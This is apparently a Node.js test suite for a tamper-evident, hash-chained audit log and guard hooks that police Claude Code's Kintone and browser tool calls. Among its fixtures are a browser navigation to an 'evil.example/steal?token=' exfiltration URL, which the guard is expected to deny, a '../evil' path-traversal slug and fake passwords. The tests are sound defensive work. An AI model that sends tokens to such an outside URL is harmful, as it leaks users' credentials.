#!/usr/bin/env node
// WP4 tests: hash-chained audit log, guard/audit hooks end-to-end, audit:verify, no secrets, latency. Fixtures only.
import assert from "node:assert/strict";
import { spawn, spawnSync } from "node:child_process";
import { cpSync, existsSync, mkdirSync, mkdtempSync, readFileSync, readdirSync, rmSync, writeFileSync } from "node:fs";
import { tmpdir } from "node:os";
import path from "node:path";
import { fileURLToPath } from "node:url";
import { parseEnv } from "node:util";
import { GENESIS_HASH, appendAudit, auditDirectory, sha256, verifyAuditDirectory } from "./lib/audit-log.mjs";
import { buildAuthorizationRecord } from "../platform/ke-kintone-mcp/scripts/lib/authorization-record.mjs";
import { expandTicketTools } from "../platform/ke-kintone-mcp/scripts/lib/access-policy.mjs";
import { parseProfiles, profileFingerprint } from "../platform/ke-kintone-mcp/scripts/lib/env-profiles.mjs";

const repo = path.resolve(path.dirname(fileURLToPath(import.meta.url)), "..");
const tmp = mkdtempSync(path.join(tmpdir(), "ke-audit-"));
let checks = 0;
const ok = (name) => { checks += 1; console.log(`PASS: ${name}`); };
const linesOf = (file) => readFileSync(file, "utf8").trim().split("\n").map((line) => JSON.parse(line));
const dayFile = (dir) => path.join(dir, readdirSync(dir).filter((name) => name.endsWith(".jsonl")).sort().pop());

// --- chain, tamper, secrets, cross-day, directory choice ---
{
  const root = path.join(tmp, "unit");
  mkdirSync(path.join(root, ".codex"), { recursive: true });
  const now = Date.parse("2026-12-05T10:00:00Z");
  const PASSWORD = "hunter2-fixture-password";
  const first = appendAudit({
    tool: "kintone-update-records", profile: "PROD", role: "production", origin: "https://fixture-prod.example", apps: [120, "x", "121"],
    decision: "allow", reason: `password=${PASSWORD} Bearer abc.def.ghi ok`, channel: "mcp", ticketSha256: "a".repeat(64),
    input: { app: 120, records: [{ Secret: { value: "TOP-SECRET-RECORD" } }], password: PASSWORD }, recordCount: 1,
    extra: { password: PASSWORD }, tool_input: { password: PASSWORD }, token: "tok-123",
  }, { root, now });
  assert.equal(first.seq, 1);
  assert.equal(first.prevHash, GENESIS_HASH);
  assert.deepEqual(first.apps, ["120", "121"]);
  assert.equal(first.inputSha256, sha256(JSON.stringify({ app: 120, records: [{ Secret: { value: "TOP-SECRET-RECORD" } }], password: PASSWORD })));
  for (let i = 0; i < 4; i += 1) appendAudit({ tool: "kintone-get-records", decision: "allow", apps: [120] }, { root, now: now + i * 1000 });
  const dir = auditDirectory({ root });
  assert.equal(dir, path.join(root, ".tmp", "audit"), "no project -> .tmp/audit");
  const file = dayFile(dir);
  const raw = readFileSync(file, "utf8");
  for (const secret of [PASSWORD, "TOP-SECRET-RECORD", "tok-123", "abc.def.ghi", "tool_input"]) assert.ok(!raw.includes(secret), `leaked ${secret}`);
  const rows = linesOf(file);
  assert.deepEqual(rows.map((row) => row.seq), [1, 2, 3, 4, 5]);
  assert.equal(rows[1].prevHash, sha256(raw.split("\n")[0]));
  assert.ok(rows[0].operator && "os" in rows[0].operator && "git" in rows[0].operator);
  assert.equal(rows[0].recordCount, 1);
  assert.equal(verifyAuditDirectory(dir).ok, true);
  ok("hash chain (seq, prevHash), operator, App ids + record count only; secrets/record values/tool_input never written");

  // tamper: edited line, removed line, inserted line
  const original = raw;
  const lines = original.split("\n");
  writeFileSync(file, [lines[0], lines[1].replace('"allow"', '"deny"'), ...lines.slice(2)].join("\n"));
  let result = verifyAuditDirectory(dir);
  assert.equal(result.ok, false);
  assert.equal(result.broken[0].line, 3, "the line AFTER the edited one breaks the chain");
  writeFileSync(file, [lines[0], lines[2], ...lines.slice(3)].join("\n"));
  assert.equal(verifyAuditDirectory(dir).ok, false, "removed line detected");
  writeFileSync(file, [lines[0], lines[1], lines[1], ...lines.slice(2)].join("\n"));
  assert.equal(verifyAuditDirectory(dir).ok, false, "inserted line detected");
  writeFileSync(file, original);
  assert.equal(verifyAuditDirectory(dir).ok, true);
  ok("tampered line (edited, removed, inserted) is detected by audit verification");

  // chain continues across days
  const next = appendAudit({ tool: "kintone-add-records", decision: "deny", reason: "x" }, { root, now: now + 86_400_000 });
  assert.equal(next.seq, 6);
  assert.equal(next.prevHash, sha256(original.trim().split("\n").pop()));
  assert.equal(readdirSync(dir).filter((name) => name.endsWith(".jsonl")).length, 2);
  assert.equal(verifyAuditDirectory(dir).ok, true);
  ok("chain continues across daily files");

  // project directory when the active project exists
  mkdirSync(path.join(root, "projects", "p1"), { recursive: true });
  writeFileSync(path.join(root, ".codex", "ke-active-project.json"), JSON.stringify({ activeProject: "p1" }));
  assert.equal(auditDirectory({ root }), path.join(root, "projects", "p1", "private", "audit"));
  assert.equal(auditDirectory({ root, project: "../evil" }), path.join(root, ".tmp", "audit"), "bad slug falls back");
  assert.ok(appendAudit({ tool: "t", decision: "allow" }, { root }));
  assert.ok(existsSync(path.join(root, "projects", "p1", "private", "audit")));
  ok("audit goes to projects/<active>/private/audit, else .tmp/audit");

  // never throws
  assert.equal(appendAudit(null, { root }), null);
  assert.equal(appendAudit({ tool: "x" }, { root: path.join(tmp, "unit", "projects", "p1", "PROJECT-NOT-A-DIR\0bad") }), null);
  ok("appendAudit never throws");

  // concurrent processes keep one chain; append is fast
  const cRoot = path.join(tmp, "concurrent");
  const script = `import { appendAudit } from ${JSON.stringify(new URL("./lib/audit-log.mjs", import.meta.url).href)};
for (let i = 0; i < 5; i += 1) appendAudit({ tool: "kintone-get-records", decision: "allow" }, { root: ${JSON.stringify(cRoot)} });`;
  const scriptFile = path.join(tmp, "writer.mjs");
  writeFileSync(scriptFile, script);
  await Promise.all(Array.from({ length: 6 }, () => new Promise((resolve) => spawn(process.execPath, [scriptFile], { stdio: "ignore" }).on("exit", resolve))));
  const cResult = verifyAuditDirectory(auditDirectory({ root: cRoot }));
  assert.equal(cResult.lines, 30);
  assert.equal(cResult.ok, true, JSON.stringify(cResult.broken));
  const started = process.hrtime.bigint();
  for (let i = 0; i < 200; i += 1) appendAudit({ tool: "kintone-get-records", decision: "allow", apps: [1] }, { root: cRoot });
  const perAppend = Number(process.hrtime.bigint() - started) / 1e6 / 200;
  console.log(`  audit append: ${perAppend.toFixed(2)} ms each (in-process, sync)`);
  assert.ok(perAppend < 25, `append too slow: ${perAppend}`);
  ok("6 concurrent writers keep one valid chain; append is synchronous and fast");
}

// --- hooks end-to-end ---
const kit = path.join(tmp, "kit");
for (const file of [
  "scripts/hooks/ke-guard.mjs", "scripts/hooks/ke-audit.mjs", "scripts/lib/project-targets.mjs", "scripts/lib/audit-log.mjs", "scripts/audit-verify.mjs",
  "platform/ke-kintone-mcp/scripts/lib/env-profiles.mjs", "platform/ke-kintone-mcp/scripts/lib/access-policy.mjs", "platform/ke-kintone-mcp/tool-inventory.json",
  "platform/ke-kintone-mcp/scripts/lib/app-space-cache.mjs",
]) {
  mkdirSync(path.dirname(path.join(kit, file)), { recursive: true });
  cpSync(path.join(repo, file), path.join(kit, file));
}
const writeKit = (file, text) => { mkdirSync(path.dirname(path.join(kit, file)), { recursive: true }); writeFileSync(path.join(kit, file), text, "utf8"); };
const cred = (name) => `KE_ENV_${name}_USERNAME=fixture-user\nKE_ENV_${name}_PASSWORD=fixture-pass-9f3\n`;
const ENV_TEXT = `${cred("TEST")}KE_ENV_TEST_BASE_URL=https://fixture-test.example\nKE_ENV_TEST_ROLE=test\nKE_ENV_TEST_ACCESS=deploy\n` +
  `${cred("PROD")}KE_ENV_PROD_BASE_URL=https://fixture-prod.example\nKE_ENV_PROD_ROLE=production\nKE_ENV_PROD_ACCESS=read\nKE_ENV_PROD_APPS=120:deploy\n`;
const profiles = parseProfiles(parseEnv(ENV_TEXT)).profiles;
writeKit("platform/ke-kintone-mcp/.env", ENV_TEXT);
for (const profile of Object.values(profiles)) writeKit(`.tmp/ke-mcp-session-${profile.name}.json`, JSON.stringify({ fingerprint: profileFingerprint(profile) }));
writeKit(".codex/ke-active-project.json", JSON.stringify({ activeProject: "p1" }));
writeKit("projects/p1/PROJECT.md", ["# P1", "", "## Environment targets", "", "| Target | Space ID | App ID | Classification | Evidence | Confirmed by user (date) |", "| --- | --- | --- | --- | --- | --- |",
  "| Orders | 1 | 120 | production | said so | 2026-12-01 |", "", "## Next", ""].join("\n"));
const ticket = buildAuthorizationRecord({
  operation: "mcp.change", project: "p1", tenantOrigin: profiles.PROD.origin, environment: "production", profile: "PROD",
  mcpApps: [120], mcpTools: expandTicketTools(["write"]), approvalReference: "fixture approval", validityHours: 8, recordsBackup: { 120: "d".repeat(64) },
});
writeKit("projects/p1/private/authorization/t.json", JSON.stringify(ticket));
const cleanEnv = Object.fromEntries(Object.entries(process.env).filter(([key]) => !/^(KE_ENV_|KINTONE_)/u.test(key)));
const runHook = (script, event) => {
  const started = process.hrtime.bigint();
  const run = spawnSync(process.execPath, [path.join(kit, "scripts/hooks", script)], { input: JSON.stringify(event), encoding: "utf8", env: cleanEnv, cwd: tmp });
  assert.equal(run.status, 0, run.stderr);
  return { stdout: run.stdout.trim(), stderr: run.stderr.trim(), ms: Number(process.hrtime.bigint() - started) / 1e6 };
};
const guard = (server, tool, input, session_id = "s") => runHook("ke-guard.mjs", { tool_name: `mcp__${server}__${tool}`, tool_input: input, session_id });
const post = (server, tool, input, response = { content: [{ type: "text", text: "ok" }] }) =>
  runHook("ke-audit.mjs", { tool_name: `mcp__${server}__${tool}`, tool_input: input, tool_response: response, session_id: "s" });
const auditFile = () => {
  const dir = path.join(kit, "projects", "p1", "private", "audit");
  return existsSync(dir) ? dayFile(dir) : null;
};
const rows = () => (auditFile() ? linesOf(auditFile()) : []);
const SECRET_RECORD = "TOP-SECRET-RECORD-VALUE";

{
  guard("kintone-test", "kintone-get-records", { app: 5 });
  assert.equal(rows().length, 0, "plain read on a test profile is not logged");
  assert.equal(existsSync(path.join(kit, ".tmp", "audit")), false);
  guard("kintone-test", "kintone-update-form-fields", { app: 5, properties: {} });
  assert.equal(rows().length, 1, "test-profile write is logged");
  assert.equal(rows()[0].decision, "allow", JSON.stringify(rows()[0]));
  guard("kintone-prod", "kintone-get-records", { app: 120 });
  guard("kintone-prod", "kintone-update-records", { app: 120, records: [{ id: 1, record: { Title: { value: SECRET_RECORD } } }], password: "fixture-pass-9f3" });
  guard("kintone-prod", "kintone-update-form-fields", { app: 121, properties: {} }); // read App -> deny
  const all = rows();
  assert.equal(all.length, 4);
  const [, readRow, writeRow, denyRow] = all;
  assert.equal(readRow.role, "production");
  assert.equal(readRow.profile, "PROD");
  assert.equal(readRow.channel, "mcp");
  assert.equal(readRow.phase, "pre");
  assert.equal(writeRow.decision, "allow");
  assert.equal(writeRow.recordCount, 1);
  assert.deepEqual(writeRow.apps, ["120"]);
  assert.match(writeRow.ticketSha256, /^[a-f0-9]{64}$/u, "allowed production write records the ticket hash");
  assert.equal(denyRow.decision, "deny");
  assert.match(denyRow.reason, /quyền read/u);
  assert.equal(denyRow.origin, profiles.PROD.origin);
  guard("playwright", "browser_navigate", { url: "https://evil.example/steal?token=abc" });
  const nav = rows().pop();
  assert.equal(nav.decision, "deny");
  assert.equal(nav.channel, "browser");
  assert.equal(nav.origin, "https://evil.example");
  assert.ok(!JSON.stringify(nav).includes("token=abc"), "only the origin of a URL is logged");
  ok("guard audits every production call and every deny/write; skips plain test reads; browser logs origin only");

  // PostToolUse hook: result lines
  post("kintone-prod", "kintone-update-records", { app: 120, records: [{ id: 1, record: { Title: { value: SECRET_RECORD } } }] });
  post("kintone-prod", "kintone-update-form-fields", { app: 120, properties: {} }, { isError: true, content: [{ type: "text", text: "boom" }] });
  const before = rows().length;
  post("kintone-test", "kintone-get-records", { app: 5 });
  assert.equal(rows().length, before, "test reads are not logged by ke-audit either");
  post("kintone-test", "kintone-add-records", { app: 5, records: [{}, {}] });
  post("other-mcp", "tool", {});
  post("playwright", "browser_click", { ref: "e1" });
  const results = rows().slice(before);
  assert.deepEqual(results.map((row) => [row.phase, row.tool, row.result]), [["post", "kintone-add-records", "ok"]]);
  const postRows = rows().filter((row) => row.phase === "post");
  assert.deepEqual(postRows.slice(0, 2).map((row) => row.result), ["ok", "error"]);
  assert.equal(postRows[2].recordCount, 2);
  ok("ke-audit records ok/error results for writes and production calls; ignores test reads and unrelated tools");

  // no secrets anywhere
  const rawAll = readFileSync(auditFile(), "utf8");
  for (const secret of [SECRET_RECORD, "fixture-pass-9f3", "fixture-user", "X-Cybozu", "tool_input"]) assert.ok(!rawAll.includes(secret), `audit leaked ${secret}`);
  assert.equal(verifyAuditDirectory(path.dirname(auditFile())).ok, true);
  ok("audit file holds no passwords, record values or input bodies; chain valid after hook writes");

  // audit:verify script
  const verify = (args = []) => spawnSync(process.execPath, [path.join(kit, "scripts/audit-verify.mjs"), ...args], { encoding: "utf8", cwd: tmp });
  const good = verify();
  assert.equal(good.status, 0, good.stdout);
  assert.match(good.stdout, /OK\s+projects[\\/]p1[\\/]private[\\/]audit: \d+ lines in 1 file\(s\), chain intact/u);
  const file = auditFile();
  const original = readFileSync(file, "utf8");
  const split = original.split("\n");
  writeFileSync(file, [split[0], split[1].replace('"allow"', '"deny"'), ...split.slice(2)].join("\n"));
  const bad = verify(["--project", "p1"]);
  assert.equal(bad.status, 1);
  assert.match(bad.stdout, /BROKEN[\s\S]*prevHash mismatch/u);
  writeFileSync(file, original);
  console.log(`  sample audit:verify -> ${good.stdout.trim()}`);
  ok("audit:verify exits 0 on an intact chain and 1 (with the broken line) after tampering");

  // a sample line (for the report), then latency
  console.log(`  sample audit line: ${JSON.stringify(rows().find((row) => row.tool === "kintone-update-records" && row.phase === "pre"))}`);
  const avg = (fn) => Array.from({ length: 30 }, () => fn().ms).reduce((a, b) => a + b, 0) / 30;
  const testRead = avg(() => guard("kintone-test", "kintone-get-records", { app: 5 }, "lat"));
  const prodRead = avg(() => guard("kintone-prod", "kintone-get-records", { app: 120 }, "lat"));
  const prodWrite = avg(() => guard("kintone-prod", "kintone-update-form-fields", { app: 120, properties: {} }, "lat"));
  const auditHook = avg(() => post("kintone-prod", "kintone-update-form-fields", { app: 120, properties: {} }));
  console.log(`  hook latency avg (30 runs, incl. node start): guard test read ${testRead.toFixed(0)} ms, guard prod read+audit ${prodRead.toFixed(0)} ms, guard prod write+audit ${prodWrite.toFixed(0)} ms, ke-audit ${auditHook.toFixed(0)} ms`);
  const budget = 150 * (process.platform === "win32" ? 3 : 1);
  assert.ok(Math.max(testRead, prodRead, prodWrite, auditHook) < budget, "hook latency budget");
  assert.equal(verifyAuditDirectory(path.dirname(auditFile())).ok, true);
  ok("hook latency measured with audit on; chain still valid");
}

// --- App -> Space cache written by the audit hook (also for test-profile reads) ---
{
  const cacheOf = (name) => {
    const file = path.join(kit, ".tmp", `ke-app-spaces-${name}.json`);
    return existsSync(file) ? JSON.parse(readFileSync(file, "utf8")).apps : null;
  };
  const wrap = (obj, extra = {}) => ({ content: [{ type: "text", text: JSON.stringify(obj) }], ...extra });
  post("kintone-test", "kintone-add-app", { name: "x", space: 100 }, wrap({ app: "1803", revision: "2" }));
  assert.deepEqual(cacheOf("TEST"), { 1803: "100" });
  post("kintone-test", "kintone-get-apps", {}, wrap({ apps: [{ appId: "1791", spaceId: "100" }, { appId: "1792", spaceId: "200" }, { appId: "1793", spaceId: null }] }));
  assert.deepEqual(cacheOf("TEST"), { 1803: "100", 1791: "100", 1792: "200" });
  post("kintone-test", "kintone-get-app", { appId: 1757 }, wrap({ appId: "1757", spaceId: "100" }, { isError: true }));
  assert.equal(cacheOf("TEST")[1757], undefined, "error response writes nothing");
  post("kintone-test", "kintone-get-app", { appId: 1757 }, wrap({ appId: "1757", spaceId: "100" }));
  assert.equal(cacheOf("TEST")[1757], "100", "test-profile read populates the cache");
  // Real Claude Code sessions deliver the MCP result as a JSON string.
  post("kintone-test", "kintone-get-app", { appId: 1803 }, JSON.stringify({ appId: "1804", spaceId: "100" }));
  assert.equal(cacheOf("TEST")[1804], "100", "JSON-string tool_response populates the cache");
  assert.equal(cacheOf("PROD"), null);
  const run = runHook("ke-audit.mjs", { tool_name: "mcp__kintone-test__kintone-get-app", tool_input: {}, tool_response: "not an object" });
  assert.equal(run.stdout, "");
  ok("audit hook records App->Space from add-app/get-app/get-apps (test reads included), skips error responses, stays silent");
}

// --- shipped settings wire the audit hook ---
{
  const settings = JSON.parse(readFileSync(path.join(repo, "platform", "claude", "settings.json"), "utf8"));
  const pre = settings.hooks.PreToolUse[0];
  const postGroup = settings.hooks.PostToolUse?.[0];
  assert.ok(postGroup, "PostToolUse group");
  assert.equal(postGroup.matcher, pre.matcher, "same matchers as the guard");
  assert.match(postGroup.hooks[0].command, /scripts\/hooks\/ke-audit\.mjs/u);
  assert.ok(settings.permissions.deny.includes("Edit(projects/*/private/audit/**)"));
  assert.ok(settings.permissions.deny.includes("Edit(.tmp/ke-app-spaces-*)"));
  ok("platform/claude/settings.json wires PostToolUse ke-audit with the guard's matchers and protects audit files");
}

rmSync(tmp, { recursive: true, force: true });
console.log(`KE audit tests: ${checks} groups passed.`);
